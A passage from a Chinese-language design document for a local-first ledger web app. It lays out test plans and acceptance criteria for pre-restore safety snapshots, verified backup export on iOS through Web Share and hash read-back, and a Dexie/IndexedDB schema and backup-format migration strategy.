| ID | 用例 | 断言要点 |
|---|---|---|
| S1 | 有数据时恢复 → 自动创建快照 | 快照 counts 与恢复前一致；payload 深比较一致 |
| S2 | 快照写入失败（mock `snapshots.add` reject）→ 恢复中止 | 主库数据**完全未变**；抛"安全快照创建失败" |
| S3 | 快照回读校验失败（mock `get` 返回 undefined）→ 恢复中止 | 主库未变 |
| S4 | 恢复成功后撤销 | 三表与快照 payload 深比较一致（含 id/createdAt/updatedAt） |
| S5 | 关闭并重开数据库后撤销仍可用 | 安全库持久化；撤销成功 |
| S6 | 连续 5 次恢复 | 只保留 3 份快照；最老的被淘汰；每份都可读 |
| S7 | TTL 过期清理 | 31 天前的快照被 `prune` 删除；未过期保留 |
| S8 | 容量超限 | 先淘汰最老；仍超限则 fail-closed |
| S9 | 当前库为空时恢复 | 允许不创建快照（或创建空快照），恢复正常 |
| S10 | 撤销也会创建快照 | 撤销链最多 3 步；不出现无限增长 |
| S11 | 快照的一致性读取 | 快照 reads 在同一事务内（可用 mock 记录事务边界） |
| S12 | 恢复失败后快照存在 | 可下载/恢复该快照 |
| S13 | 空备份恢复后 D1 场景 | 分类为空时恢复流程返回可识别状态（与 ensureDefaults 的衔接见 §4） |
| S14 | 状态机 | idle → confirming → snapshotting → applying → done/failed 的非法转换被拒绝 |

#### 2.7.2 手工验收（iPhone 12 / 390×844 与 430×932）

1. 记 10 笔（跨 2 个月）→ 导出一份旧备份（3 笔）→ 恢复 → 看到结果 Sheet（含"原账本 10 笔已存为安全快照"）。
2. 点"撤销这次恢复" → 确认 → 账本恢复 10 笔；刷新页面后仍能撤销（安全库持久）。
3. 再恢复一次 → 保存第 4 份快照 → 最老的一份从"安全快照"列表消失。
4. 断网/清缓存模拟快照失败（DevTools 把 safety DB 的 `add` 打断）→ 恢复被中止，账本未变。
5. 两个标签页：A 恢复 → B 出现"请刷新"提示条。

### 2.8 验收标准

- [ ] 恢复（当前库非空）**100%** 先创建安全快照；快照失败 → 恢复中止、主库零变化（S2/S3 通过）。
- [ ] 撤销在"恢复后立即"和"刷新页面后"都可用，且逐字段精确还原（S4/S5 通过）。
- [ ] 最多保留 3 份快照、30 天过期、超限淘汰（S6/S7/S8 通过）。
- [ ] 主库 schema 仍为 `version(1)`，未新增 store（diff 检查 `src/repositories/db.ts`）。
- [ ] 恢复结果 Sheet 首屏可见"撤销"入口；从设置页"安全快照"列表可恢复/下载/删除。
- [ ] 其它标签页在恢复/撤销后出现刷新提示（storage 事件）。
- [ ] 新增/修改单测全部通过；`npm test` 无回归；`npm run build` 通过。
- [ ] 不新增运行时依赖（`package.json` diff 为空）。

### 2.9 回滚方式

- 代码回滚：`git revert` 本功能的提交并重新发布；主库 schema 未变，老版本可正常打开（无 downgrade 问题）。
- 残留数据：安全库为独立库，回滚后成为"孤儿库"（不影响应用；不会自动读）。提供一次性的清理入口（设置页"安全快照"若存在则仍可见；否则用浏览器清除站点数据时一并删除）。
- 若撤销功能出现严重 bug：先在设置页隐藏"撤销"入口（只保留"下载安全快照"），数据仍然安全；修复后再放出。
- 不涉及数据库 schema 回滚、不涉及服务端。

---

## 3. D3：iOS / 独立模式下载兜底与"成功"验证

### 3.1 现状与证据

【现状】备份/CSV 都走同一个 `downloadFile`：

| 事实 | 证据 |
|---|---|
| Blob + 临时 `<a download>` + 立刻 `revokeObjectURL`；anchor 未挂载 DOM | `src/services/backup.ts:159-162` |
| 调用后**无条件**提示"备份文件已生成" | `src/views/SettingsView.vue:19-24`（`message.value = '备份文件已生成'`） |
| 无 `try/catch`、无能力探测、无 iOS 兜底、无结果校验 | 同上；全仓库无 `navigator.share` / `showSaveFilePicker` / `clipboard` 相关代码 |
| 文件名用 UTC 日期（本地凌晨会显示前一天） | `SettingsView.vue:21`（D14） |
| CSV 复用同一路径 | `src/services/backup.ts:164-171` |
| 平台行为 | iOS Safari / 主屏幕独立模式的 Blob 下载**未真机验证**（01-audit D3 明确标注） |

**风险本质**：备份是唯一恢复手段（README:74 也这么写），但"点击成功"被当成"文件已保存"。

### 3.2 风险与事故路径

| 路径 | 步骤 | 结果 |
|---|---|---|
| **换机前导出失败** | 旧 iPhone 准备换机 → 设置 → 备份账本 → 看到"备份文件已生成" → 直接恢复出厂 | 文件从未落盘；新机导入失败 → 全部数据丢失 |
| **独立模式无下载 UI** | 从主屏图标启动（standalone）→ 点备份 | 可能没有任何系统反馈；用户以为成功 |
| **下载被静默拦截** | 某些浏览器/设置下 `<a download>` 点击被忽略 | 同上 |
| **文件名/位置找不到** | 文件确实下载了，但用户不知道去"文件"App 哪里找；iOS 可能在"下载"文件夹 | 用户误以为失败 → 反复导出 / 放弃备份 |
| **CSV 被当成正式备份** | 用户只导出了 CSV（无法回导，D13） | 需要时无法恢复 |

### 3.3 平台能力与探测（运行时检测，不解析 UA）

| 能力 | 检测方式 | 能证明什么 | 设计用途 |
|---|---|---|---|
| Web Share（文件） | `typeof navigator.share === 'function'` 且 `typeof navigator.canShare === 'function'` 且 `navigator.canShare({ files: [probe] }) === true` | 系统分享面板可用；`share()` 的 Promise 有**明确结果**（resolve / AbortError） | iOS 首选通道 |
| `<a download>` | `'download' in document.createElement('a')` | 只能证明"属性存在"，**不能证明下载发生** | 桌面/安卓兜底 |
| File System Access API | `typeof window.showSaveFilePicker === 'function'` | 能拿到文件句柄，**可回读哈希做真验证** | 桌面 Chromium 增强 |
| Clipboard | `!!navigator.clipboard?.writeText` | 复制成功与否有 Promise | 小备份兜底 |
| `crypto.subtle` | `!!(globalThis.crypto && crypto.subtle)` | 能算 SHA-256（HTTPS/localhost 安全上下文） | 完整性校验 |
| standalone | `matchMedia('(display-mode: standalone)').matches` 或 `navigator.standalone === true` | 显示形态 | 决定提示文案 |

【事实】MDN：`navigator.share()` 需要 **安全上下文（HTTPS）**；支持 `files` 参数；**用户取消时 Promise reject `AbortError`**；当 `files` 指定但实现不支持文件分享时 reject `NotAllowedError`（[MDN: Navigator.share](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/share)）。这三条正好构成一个可判定的状态机。

【事实】MDN：`navigator.canShare()` 返回"等价 `navigator.share()` 是否会成功"（[MDN: canShare](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/canShare)）。

【事实】MDN：`window.showSaveFilePicker()` 属于 File System Access API，**Safari 不支持**（MDN 兼容表标记 Safari ❌；页面标注 experimental + secure context，[MDN: showSaveFilePicker](https://developer.mozilla.org/en-US/docs/Web/API/Window/showSaveFilePicker)）。→ 只能作为桌面增强，不能作为 iOS 方案。

【未验证】iOS Safari 与主屏幕独立模式下 `<a download>` + `blob:` 的真实行为（是否出现下载、落到哪里、是否被静默忽略）。**本方案不依赖该行为成立**，而是把它降级为"尝试 + 引导 + 可验证"。

### 3.4 候选方案对比

| 方案 | 机制 | 优点 | 缺点 | 结论 |
|---|---|---|---|---|
| A. 保留 `<a download>`，只修时序 | 挂载 anchor、延迟 revoke、try/catch | 改动最小 | 仍然**无法确认成功**；iOS standalone 可能无反应 | 作为兜底之一，不能单独用 |
| B. Web Share 优先 | `navigator.share({files})` | **唯一有明确结果信号**（resolve/cancel）的 iOS 通道；系统分享面板用户熟悉（可存"文件"/iCloud/微信） | 需要用户手势；多一次点击；用户可能分享到聊天工具而不是保存 | **iOS 首选** |
| C. File System Access | `showSaveFilePicker` → 写入 → `getFile()` 回读 | **真验证**（哈希一致） | Safari 不支持 | 桌面增强 |
| D. 剪贴板 | `clipboard.writeText(json)` | 几乎总能成功 | 大数据不适合；用户要自己粘贴保存；无法验证 | 小备份兜底 |
| E. 第三方上传/云盘 | 上传到网盘/生成链接 | 跨设备方便 | **违反"不上传数据"的产品承诺** | ❌ 禁止 |

**推荐：阶梯式 B → C → A → D，外加 F（回读校验）作为唯一的"已验证"状态。** 见 3.5/3.6。

### 3.5 推荐阶梯与交互约束

#### 3.5.1 交付阶梯（按能力自动选择，不按 UA 判断）

```text
L0 生成备份：createBackup()（单只读事务）→ 序列化 JSON → SHA-256 → 存 lastExport 元数据
L1 Web Share：canShare({files}) 为 true → 在 Sheet 里点"分享/存储" → share()（必须在点击手势内同步调用）
L2 文件保存（桌面）：showSaveFilePicker 存在 → 选择位置 → 写入 → 回读 getFile() 比对哈希
L3 锚点下载：a[download] 挂载到 DOM → click → 延迟 revoke → 显示"若未看到文件"的 iOS 指引
L4 剪贴板：备份 ≤ 1 MiB → 复制 JSON → 引导粘贴到备忘录/邮件
L5 回读校验：任何交付方式之后，都提供"验证备份"入口（选文件 → 解析 → 哈希比对）
```

#### 3.5.2 交互约束（必须遵守）

| # | 约束 | 原因 |
|---|---|---|
| C1 | **Web Share 必须在点击事件处理函数内直接调用**，之前不能 `await` 别的异步操作 | 分享需要 transient user activation；先 await 会丢手势 |
| C2 | 因此把导出拆成两步：第一次点击"备份账本" → 生成并展示 ExportSheet（含摘要）；第二次点击"分享/存储" → 立即调用对应 API | 多一次点击，换取可靠的手势与准确反馈 |
| C3 | **绝不在没有成功信号时显示"备份成功/已生成"** | 见 3.6 状态表 |
| C4 | 文件已生成但未验证时，状态必须是"待验证"，并在设置页持续可见 | 让"没验证过"这件事本身可见 |
| C5 | 文件名用**本地日期**（`localDate()`），例如 `caelum-ledger-2026-12-13.json` | 修 D14；跨时区不误导 |
| C6 | revoke 延迟（≥60s）并在 `pagehide` 时兜底 revoke；anchor 先挂 DOM | 修复"立刻 revoke 导致下载被中断"的常见 bug |
| C7 | 全流程 `try/catch`，错误转成中文可执行提示 | 当前无 catch（D3 根因之一） |
| C8 | 分享/下载完成后给**下一步指引**（去"文件"App 哪里找；如何验证） | iOS 用户不知道文件在哪 |

#### 3.5.3 ExportSheet（新 UI 面）

- 内容：账本摘要（N 笔、时间范围、大小）、"分享/存储到文件"（iOS 主按钮）、"下载文件"（桌面/兜底）、"验证备份"（已导出后可用）、"复制内容"（≤1 MiB 才出现）。
- 视觉：复用 05-components 的 Sheet 规范；token 用 `--cl-radius-sheet: 30px`、`--cl-hit-min: 44px`、`--cl-fs-body: 17px`、`--cl-fs-footnote: 13px`、`--cl-dur-sheet: 420ms`、`--cl-ease-sheet`；状态色用 `--cl-accent`（已交付/已验证）与 `--cl-warn`（未验证/即将过期）。
- 关闭：下滑 / 点遮罩 / Esc（桌面）。

### 3.6 "下载成功"如何被真实验证（本章核心）

#### 3.6.1 每个信号的真实含义

| 信号 | 能证明 | **不能证明** | 允许的文案 |
|---|---|---|---|
| `share()` resolve | 用户完成了一次系统分享会话（选择目标并提交） | 文件在"文件"App 的哪个位置；用户是否分享到了聊天窗口 | "已交给系统；请确认已保存到「文件」" |
| `share()` reject `AbortError` | 用户主动取消 | — | "已取消，未生成文件" |
| `share()` reject `NotAllowedError` | 当前实现不支持文件分享 | — | 自动降级到下一通道 |
| `showSaveFilePicker` + 写入 + `getFile()` 哈希一致 | **文件确实写入且内容完整** | 用户之后是否删除 | "备份已保存并校验一致" |
| `a.click()` 返回 | 只是触发了一次点击 | 下载是否发生、文件是否落盘 | "已发起下载；若没看到文件，请按指引操作或改用分享" |
| `visibilitychange` 变 hidden（2s 内） | 可能有系统 UI 弹出 | 是否保存 | 仅作为提示，**不作为成功依据** |
| 回读校验（选文件 → SHA-256 比对） | **这份文件真实存在、内容与导出时逐字节一致** | 文件名/位置是否会被用户改动 | "备份已验证：N 笔" |
| 导入成功 | 文件可被当前版本解析并写入 | 文件是否完整（校验可能通过但内容已被替换为合法数据） | "备份可用（已导入）" |

#### 3.6.2 交互状态机（必须落进 `settings-export.ts` 并单测）

```text
idle
 → generating（生成 JSON + SHA-256）
 → ready（显示摘要与通道）
 → delivering:share | delivering:picker | delivering:download | delivering:clipboard
 → delivered:shared | delivered:saved | delivered:attempted | cancelled | failed
 → verified（回读哈希一致）| unverified（超时/未验证）
```

状态持久化（localStorage，key `cl.backup.lastExport`，不含账单内容）：

```ts
interface ExportMeta {
  exportedAt: string        // ISO
  localDate: string         // 本地日期，用于文件名
  fileName: string
  sha256: string            // 对导出文本逐字节哈希
  bytes: number
  counts: { transactions: number; categories: number; settings: number }
  dateRange: { from: string; to: string } | null
  delivery: 'shared' | 'saved' | 'download-attempted' | 'clipboard' | 'unknown'
  verifiedAt: string | null // 回读校验通过时间
  appVersion: string
}
```

#### 3.6.3 回读校验（真正的"备份成功"）

```text
用户点"验证备份" → 选择刚才保存的文件
 → 读取文本 → 计算 SHA-256 → 解析 JSON → validateBackup
 → 哈希一致且校验通过 → 状态 verified，显示"N 笔 / 时间范围 / 与导出时间一致"
 → 哈希不一致但结构合法 → "内容与导出时不一致（可能被编辑或重新保存）"，可"仍标记为内容有效"（不写 verified）
 → 解析失败 → "不是有效的备份文件"
```

> 为什么这是"真实验证"：它同时证明了**文件存在**（用户选中了它）、**可被应用读取**（解析+校验通过）、**内容未被改动**（SHA-256 与导出时一致）。这是唯一能兼顾三者的信号。

#### 3.6.4 设置页"备份状态"行（持续可见）

| 状态 | 展示 | 触发 |
|---|---|---|
| 从未备份 | "尚未导出备份" + 主按钮"备份账本" | 无 lastExport |
| 待验证 | "上次导出：<本地日期> · 待验证" + [验证] | 有 lastExport，`verifiedAt===null` |
| 已验证 | "上次导出：<本地日期> · 已验证" + [再备份] | `verifiedAt` 存在 |
| 过期提醒 | 超过 30 天："上次备份已 N 天前，建议重新备份" | 时间比较；用 `--cl-warn` 色 |

> 这条状态行是 D3 的产品化落点：让"有没有真正备份过"成为可见事实，而不是一句 toast。

### 3.7 函数级改动点

| # | 文件 | 函数/位置 | 改动 | 类型 |
|---|---|---|---|---|
| 1 | `src/services/export.ts`（**新文件**） | `detectExportCapabilities(nav)` / `classifyShareOutcome(err)` / `shareBackupFile(file)` / `saveWithPicker(text, name)` / `triggerAnchorDownload(text, name)` / `copyToClipboard(text)` | 能力探测与各通道实现（依赖注入，便于单测） | 新增 |
| 2 | `src/services/backup.ts` | `downloadFile`（`:159-162`） | 移除"无条件成功"语义；由 `export.ts` 的通道函数替代；保留一个内部工具 `revokeLater(url)` | 修改 |
| 3 | `src/services/backup.ts` | 新增 `serializeBackup(file)` / `sha256Hex(text)` | 序列化与哈希（`crypto.subtle.digest`；无 subtle 时抛可识别错误） | 新增 |
| 4 | `src/services/backup.ts` | `createBackup`（`:138-141`） | 同一只读事务（与 D2 共用；D6 顺带修复） | 修改 |
| 5 | `src/services/storage-meta.ts` | `getLastExport` / `setLastExport` / `markVerified` | 持久化 ExportMeta（与 D2 共用文件） | 新增（D2 已建） |
| 6 | `src/views/settings-export.ts`（**新文件**） | 导出状态机纯函数 | 可单测 | 新增 |
| 7 | `src/views/SettingsView.vue` | `backup`（`:19-24`） | 改成"生成 → 打开 ExportSheet"；处理 share/picker/download/clipboard 各结果 | 修改 |
| 8 | `src/views/SettingsView.vue` | `exportCsv` 入口（`:86`） | 复用 ExportSheet 的通道与反馈（CSV 标注"仅供查看，不能导入"） | 修改 |
| 9 | `src/views/SettingsView.vue` | 模板 | 新增 ExportSheet、验证文件输入、备份状态行 | 修改 |
| 10 | `src/domain/types.ts` | 类型区 | `ExportMeta` / `ExportCapabilities` / `ExportDelivery` | 修改 |
| 11 | `tests/unit/export.test.ts`（**新文件**） | — | 能力分类、分享结果分类、哈希稳定性、回读校验 | 新增 |
| 12 | `tests/unit/settings-export.test.ts`（**新文件**） | — | 状态机用例 | 新增 |

**不改**：`package.json`（零新依赖）、`vite.config.ts`、`index.html`、schema。

### 3.8 测试方案

#### 3.8.1 单元测试（无 jsdom，用依赖注入）

| ID | 用例 | 断言 |
|---|---|---|
| E1 | 探测：share + canShare(files) 为 true | 首选通道 = share |
| E2 | 探测：无 share，有 `showSaveFilePicker` | 首选通道 = picker |
| E3 | 探测：都无，仅有 download | 首选通道 = download，且状态只能是 attempted |
| E4 | `share()` resolve | 状态 = delivered:shared；不写 verified |
| E5 | `share()` reject AbortError | 状态 = cancelled；提示不出现"成功" |
| E6 | `share()` reject NotAllowedError | 自动降级到下一通道 |
| E7 | 哈希稳定：同一备份两次序列化 | `sha256` 相同；字段顺序稳定（序列化函数负责固定顺序） |
| E8 | 回读：文件哈希一致 + 校验通过 | verified；写入 verifiedAt |
| E9 | 回读：哈希不一致 | 不写 verified；提示"可能被编辑或重新保存" |
| E10 | 回读：非 JSON / 版本不符 | 明确错误，不写 verified |
| E11 | `crypto.subtle` 缺失 | 抛可识别错误，UI 提示"当前环境不支持校验" |
| E12 | 文件名 | 用本地日期，不出现"UTC 前一天" |
| E13 | CSV 路径 | 复用同一通道；文案含"不能导入" |

#### 3.8.2 真机验收矩阵（必须真机，不接受"模拟器/桌面缩放"）

| 设备/形态 | 场景 | 期望 |
|---|---|---|
| iPhone 12（iOS 18 最新）Safari | 备份 → 分享 → 存储到"文件"→ 验证 | 分享面板出现；取消有取消态；保存后回读验证通过 |
| 同上，主屏幕 standalone | 同上 | 分享面板可用（若不可用 → 走下载引导 + 复制兜底；记录实测） |
| 现代 iPhone（iOS 26/27 最新）Safari + standalone | 同上 | 同上；记录差异 |
| 375×812 紧凑档（iPhone X/XS/11 Pro 或 12 mini）模拟 | UI 不溢出、按钮 ≥44pt | 通过 |
| 桌面 Chrome | picker 保存 → 回读哈希 | "已保存并校验一致" |
| 桌面 Safari | download 兜底 | 状态"已发起下载"，随后回读验证可通过 |
| 桌面 Firefox | download 兜底 | 同上 |
| Android Chrome（可选） | share 文件 | 分享面板可用 |

#### 3.8.3 异常路径

- 分享时切后台/来电 → 回来状态正确（cancelled 或 resumed）。
- 生成时存储不足（QuotaExceeded）→ 明确中文错误 + 重试。
- 大备份（1000 笔 / ~1MB）→ 分享/下载仍可用；剪贴板通道不出现。
- 空账本备份 → 允许导出；摘要显示 0 笔并提示。

### 3.9 验收标准

- [ ] iOS Safari 与 standalone 下都能完成一次**可验证**的备份（分享保存 → 回读哈希一致），连续 3 次成功。
- [ ] 全仓库不再出现"点击后无条件成功"的文案（例如 `备份文件已生成` 被状态化文案替代）。
- [ ] 取消分享 → 显示"已取消"，不显示成功。
- [ ] 无分享能力时自动降级，且状态永远不高于"已发起下载/已复制"。
- [ ] "验证备份"可对任意导出文件给出 通过 / 内容不一致 / 非有效备份 三态。
- [ ] 设置页备份状态行正确反映 从未备份 / 待验证 / 已验证 / 超过 30 天。
- [ ] 文件名使用本地日期；revoke 不再立即执行；有 `try/catch`。
- [ ] 单测 E1–E13 通过；`npm test` 与 `npm run build` 通过；零新依赖。
- [ ] 真机矩阵中 iOS 18 与 iOS 26/27 各至少一台完成验收（结果写回本文件 §3.8.2 或 02-ios-compat）。

### 3.10 回滚方式

- 通道选择放在一个能力对象里（`detectExportCapabilities`），可用常量强制回退到"仅 download"旧行为；无需改数据。
- 若 share 流程在真机出现阻塞性 bug：关闭"分享优先"，保留"下载 + 验证"，用户仍能完成可验证备份。
- 无 schema/数据变更，回滚零风险。

---

## 4. D4：数据库 schema 与备份格式的迁移策略

### 4.1 现状与证据

| 事实 | 证据 |
|---|---|
| 主库只有 `version(1)`，没有 `upgrade()`，也没有 `versionchange` / `blocked` 处理 | `src/repositories/db.ts:9-17` |
| 备份格式版本硬编码为 1，且**严格等于才接受** | `src/services/backup.ts:6,89`（`data.schemaVersion !== SCHEMA_VERSION` → 拒绝） |
| 初始化在 `db.open()` 之前 `count()` 并播种（D7 竞态） | `src/repositories/db.ts:20-23` |
| 初始化失败只显示静态文案，无法重试/导出 | `src/main.ts:19-22`（`'账本初始化失败，请刷新页面重试。'`） |
| 现有 7 个测试文件 52 用例，**没有迁移/升级测试** | `tests/unit/` 列表；01-audit B7 测试覆盖段 |

### 4.2 风险（未来时，但必然发生）

| 未来变更 | 若没有迁移策略会发生什么 |
|---|---|
| 给 `transactions` 加字段（如 `accountId`） | 老库里的记录缺字段；统计/列表按新字段取值得到 `undefined`；备份导入校验可能拒绝 |
| 加索引（按 `amount` / `note` 查询） | 老库索引不存在 → 查询抛错或返回空；Dexie 版本号没升则永远补不上索引 |
| 改表名/拆表 | 老数据留在旧 store，新代码读不到 → 用户看到"账本空了" |
| 删字段/改语义 | 老数据无法解释；备份 v1 导入 v2 失败 |
| 发布后发现问题需要回滚到旧版本 | 旧代码用低版本打开已升级的库 → Dexie `VersionError`；当前 `main.ts` 只会显示"初始化失败"，用户无法导出数据 |
| 备份格式升级 | v1 备份在新版本导入被拒 → 用户的旧备份全部作废 |

**为什么是 P1**：与 D2/D3 不同，它没有"今天就会出事"的触发点，但它决定了**所有未来功能能否安全上线**；一旦在没准备的情况下改 schema，第一批升级的用户就可能打不开账本。

### 4.3 迁移架构设计

#### 4.3.1 两个版本号必须分开

| 常量 | 含义 | 当前值 | 何时 +1 |
|---|---|---|---|
| `DB_VERSION` | IndexedDB（Dexie）结构版本 | 1 | 加/删 store、字段、索引、改主键 |
| `BACKUP_VERSION` | 备份 JSON 的序列化格式版本 | 1 | 备份字段/结构变化（即使 DB 没变）；**不要因为 DB 变了就自动升备份版本** |

#### 4.3.2 schema 声明与升级模板

```ts
// 设计模板：src/repositories/schema.ts（新文件）
export const DB_NAME = 'caelum-ledger'
export const DB_VERSION = 2   // 示例：下一次真实变更时改这里

// 设计模板：src/repositories/db.ts
class LedgerDatabase extends Dexie {
  constructor() {
    super(DB_NAME)

    // v1 的声明必须原样保留 —— Dexie 的升级链依赖历史版本声明
    this.version(1).stores({
      transactions: 'id, type, categoryId, date, [date+type]',
      categories: 'id, type, sortOrder, isActive',
      settings: 'key'
    })

    // v2 示例：只新增索引 + 新字段（只加不删）
    this.version(2).stores({
      // 未变化的表可以省略；本设计建议**显式重复**，降低"误删声明"的评审风险
      transactions: 'id, type, categoryId, date, accountId, [date+type]',
      categories: 'id, type, sortOrder, isActive',
      settings: 'key'
    }).upgrade(async tx => {
      // 只做"补默认值/搬数据"，禁止 clear / delete store
      await tx.table('transactions').toCollection().modify(item => {
        if (item.accountId === undefined) item.accountId = 'default'
      })
    })
  }
}
```

> Dexie API 证据（本地依赖 `node_modules/dexie/dist/dexie.d.ts:801-806`）：`version(n).stores({...})`、`stores` 支持 `null`（删除表）、`upgrade(fn)`。**本文件不引入新依赖**，Dexie 已在 `package.json` 中。

#### 4.3.3 版本规则（写成评审 checklist）

| # | 规则 | 违反后果 |
|---|---|---|
| R1 | **已发布过的 `version(n)` 声明永不修改**，只追加新版本 | Dexie 无法计算 schema diff，老用户升级失败 |
| R2 | 迁移中**禁止** `clear()` / 删除 store / 重置数据；只能"新增 + 回填" | 直接丢数据（违反 AGENTS.md "never clear stores in migrations"） |
| R3 | 新字段必须**在 upgrade 里回填默认值**，并在读取处也做默认兜底 | 老库记录缺字段导致 UI 显示 `undefined` |
| R4 | 加索引可以只改 `stores`（不需要搬数据），但必须升 `DB_VERSION` | 老库没有索引，查询静默变空 |
| R5 | 改表名/拆表用**两阶段**：vN 新建表并双写/复制；vN+1 再删旧表 | 同一升级事务里依赖"被删表的可读性"会踩 Dexie 实现细节 |
| R6 | `upgrade` 必须幂等且可重试（事务失败整体回滚，下次打开重跑） | 半迁移状态 |
| R7 | 每次版本变更必须新增**迁移夹具测试**（见 4.5） | 没人知道升级是否真的保数据 |
| R8 | 升级前必须自动生成**迁移前安全快照**（复用 D2 的安全库） | 升级出错后没有原始数据可导 |

#### 4.3.4 新装 vs 升级：两套路径都要覆盖

- **新装**（无库）：Dexie 直接按最高 `DB_VERSION` 建库，**不会执行 upgrade()**。
- **升级**（已有库）：Dexie 按版本号顺序执行各版本的 `upgrade()`。
- 因此"默认数据/默认字段"不能只写在 `upgrade()` 里，必须另有 `ensureDefaults()`：
  - 新装：`db.on('populate')` 或 `open` 后调用。
  - 升级：`upgrade` 回填 + `open` 后 `ensureDefaults()` 幂等修正。
- `ensureDefaults()` 同时修掉 **D7**（当前 `count()` 在 `open()` 之前、两标签页同时播种会 ConstraintError）：改成"`open` 之后，在 `db.transaction('rw', db.categories)` 内 `count === 0` 才 `bulkAdd`，并吞掉 ConstraintError（视为已播种）"。

#### 4.3.5 启动引导序列（设计）

```text
1) 读 localStorage['cl.dbVersion']（上次成功打开的 DB_VERSION）
2) 若 DB 已存在 且 stored < DB_VERSION：
     存在性判定：优先 indexedDB.databases()；不支持时以 localStorage flag 为准（flag 缺失视为首次安装，跳过本步）
     rawDump = await rawDumpDatabase()        // 不经过 Dexie，直接 indexedDB.open(DB_NAME) 读所有 store
     await putSafetySnapshot({ reason:'pre-migration', payload: { kind:'raw', dump: rawDump } })
     rawDump 失败 → 显示阻塞页（禁止继续升级）："无法创建迁移前快照，已停止升级。请勿清除浏览器数据。" [重试]
3) await db.open()                            // 触发 Dexie upgrade
     失败（VersionError / upgrade 抛错）→ 阻塞页：
        "数据库升级失败，已回滚到旧结构，数据未丢失。"
        [重试] [导出原始数据（raw dump）] [查看说明]
4) await ensureDefaults()                     // 幂等：分类播种 + 新字段默认值
5) localStorage['cl.dbVersion'] = DB_VERSION
6) pruneSafetySnapshots()（非阻塞）→ mount app
```

关键取舍：**第 2 步的 raw dump 不走 Dexie**，因为它必须能在"应用代码版本高于数据库版本"的情况下工作（例如用户回滚到旧版本、或新版本 upgrade 失败）。它通过 `indexedDB.open(DB_NAME)`（不带版本号）拿到当前库，遍历 `db.objectStoreNames`，用 `getAll()` 导出为 `{ storeName: rows[] }`，存进安全库。这条通道同时就是**紧急导出**能力。

> 实现注意（容易踩坑）：**不带版本号的 `indexedDB.open()` 在库不存在时会创建空库**。所以必须先做存在性判定（`indexedDB.databases()`，不支持则用 localStorage flag），确认已存在才 dump；若无法判定存在性，跳过 raw dump（首次安装本来就没有数据要保）。若因此让 Dexie 面对一个"已存在的空 v1 库"，`populate` 不会触发——由 `ensureDefaults()` 兜底。

#### 4.3.6 故障与多标签页处理

| 事件 | 处理 |
|---|---|
| `db.on('versionchange')`（另一个标签页要升级） | `db.close()` + 显示"应用已在其它标签页更新，请刷新页面" |
| `db.on('blocked')`（本页阻塞了别人的升级） | 显示"请关闭其它标签页后重试"（并尝试自动 close） |
| 升级抛错 | 事务回滚，DB 保持旧版本；显示阻塞页 + raw dump 导出，**不允许继续进入应用写数据** |
| 代码版本低于 DB 版本（回滚场景） | Dexie 抛 `VersionError` → 阻塞页："此设备上的账本已由更新版本升级。请使用新版本打开；如必须回退，请先导出原始数据。" |
| 用户清站点数据 | 无法阻止（M5 的 persist() 另议）；提示备份 |

#### 4.3.7 紧急原始导出（raw dump）设计

- 入口：阻塞页 + 设置 → 高级（折叠）→ "导出原始数据（诊断用）"。
- 输出：`caelum-ledger-raw-<本地日期>.json`，内容 `{ format:'caelum-ledger-raw', dbVersion, exportedAt, stores: { transactions:[...], categories:[...], settings:[...] } }`。
- 用途：数据库打不开/升级失败时保住数据；也可用于支持排障。
- 注意：它是原始结构，**不保证能被正式导入**（将来可提供 raw → 标准备份的转换工具，列为后续增强）。

### 4.4 备份格式前向兼容策略

#### 4.4.1 现状问题

`src/services/backup.ts:89` 要求 `schemaVersion === 1`，**没有任何迁移入口**；未来 v2 备份在 v1 应用会被拒（合理），但 v1 备份在 v2 应用**也会被拒**（不可接受——用户的旧备份会作废）。

#### 4.4.2 目标管道（导入）

```text
读取文件（大小上限，见 D11）
 → JSON.parse
 → 信封校验：format === 'caelum-ledger-backup'
 → 版本分派：
      v == CURRENT        → 直接用
      1 ≤ v < CURRENT     → 依次执行迁移链 migrateV1toV2 → migrateV2toV3 → ...
      v > CURRENT         → 拒绝，提示"此备份由更新版本导出（vX），请更新应用后再导入"（不写库）
 → 迁移后再做**严格校验**（现有 validateBackup 的字段/引用/重复/金额/日期规则）
 → 预览摘要（笔数/分类/时间范围/是否为空）
 → 用户确认 → 写事务（现状）
```

关键顺序变化：**现在是"先严格校验再写"，未来必须是"先解版本 → 迁移 → 再严格校验"**。迁移函数只能做"补字段/改名/默认值"，不得跳过校验。

#### 4.4.3 备份信封（v2 目标态，设计）

```ts
interface BackupEnvelope {
  format: 'caelum-ledger-backup'
  schemaVersion: number          // 备份格式版本
  exportedAt: string             // ISO
  appVersion: string             // 导出时的应用版本（v2 新增）
  counts: { transactions: number; categories: number; settings: number }  // v2 新增
  dateRange: { from: string; to: string } | null                            // v2 新增
  integrity: { algo: 'sha256'; value: string } | null                       // v2 新增：对 payload 规范序列化后哈希
  transactions: Transaction[]
  categories: Category[]
  settings: AppSettings[]
}
```

兼容规则：

| 规则 | 说明 |
|---|---|
| 新版本应用必须能导入**所有**历史版本 | 迁移链 + 夹具测试保证 |
| 旧版本应用导入新版本备份 | 明确拒绝，文案要可执行（"请更新应用"），**不写库** |
| 迁移链只增不改 | `migrateV1toV2` 一旦发布不得修改；发现 bug 用新函数叠加 |
| 未知字段 | 导入时忽略（不报错），避免"旧应用无法导入新备份"以外的额外破坏 |
| integrity 缺失 | v1 备份没有 integrity → 允许导入（标记"未经完整性校验"）；v2 有则校验，不匹配 → 拒绝并提示可能损坏/被修改 |
| 空备份 | 保持现状（允许，但 UI 强确认）；恢复后由 `ensureDefaults()` 补分类（顺带修 D1） |

#### 4.4.4 导出策略

- 始终导出**当前版本**信封（v2 之后都带 appVersion/counts/integrity）。
- 导出前做一次"自校验"：把生成的 JSON 用同一套 validateBackup 跑一遍，失败则**不提供下载**并报错（避免导出坏文件）。
- 文件名带本地日期（D14）与版本号（可选）。

### 4.5 迁移测试用例清单（夹具驱动）

夹具目录建议：`tests/fixtures/backup/v1-basic.json`、`v1-empty.json`、`v1-unknown-fields.json`、`v2-basic.json`、`v3-future.json`；DB 夹具用 fake-indexeddb 在测试内构造旧版本数据。

| ID | 场景 | 期望 |
|---|---|---|
| M1 | 全新安装：无库 → 打开 | 建库为当前 `DB_VERSION`；分类播种一次；无 upgrade 副作用 |
| M2 | 全新安装：两标签页同时初始化 | 只播种一次；不抛 ConstraintError（D7 修复） |
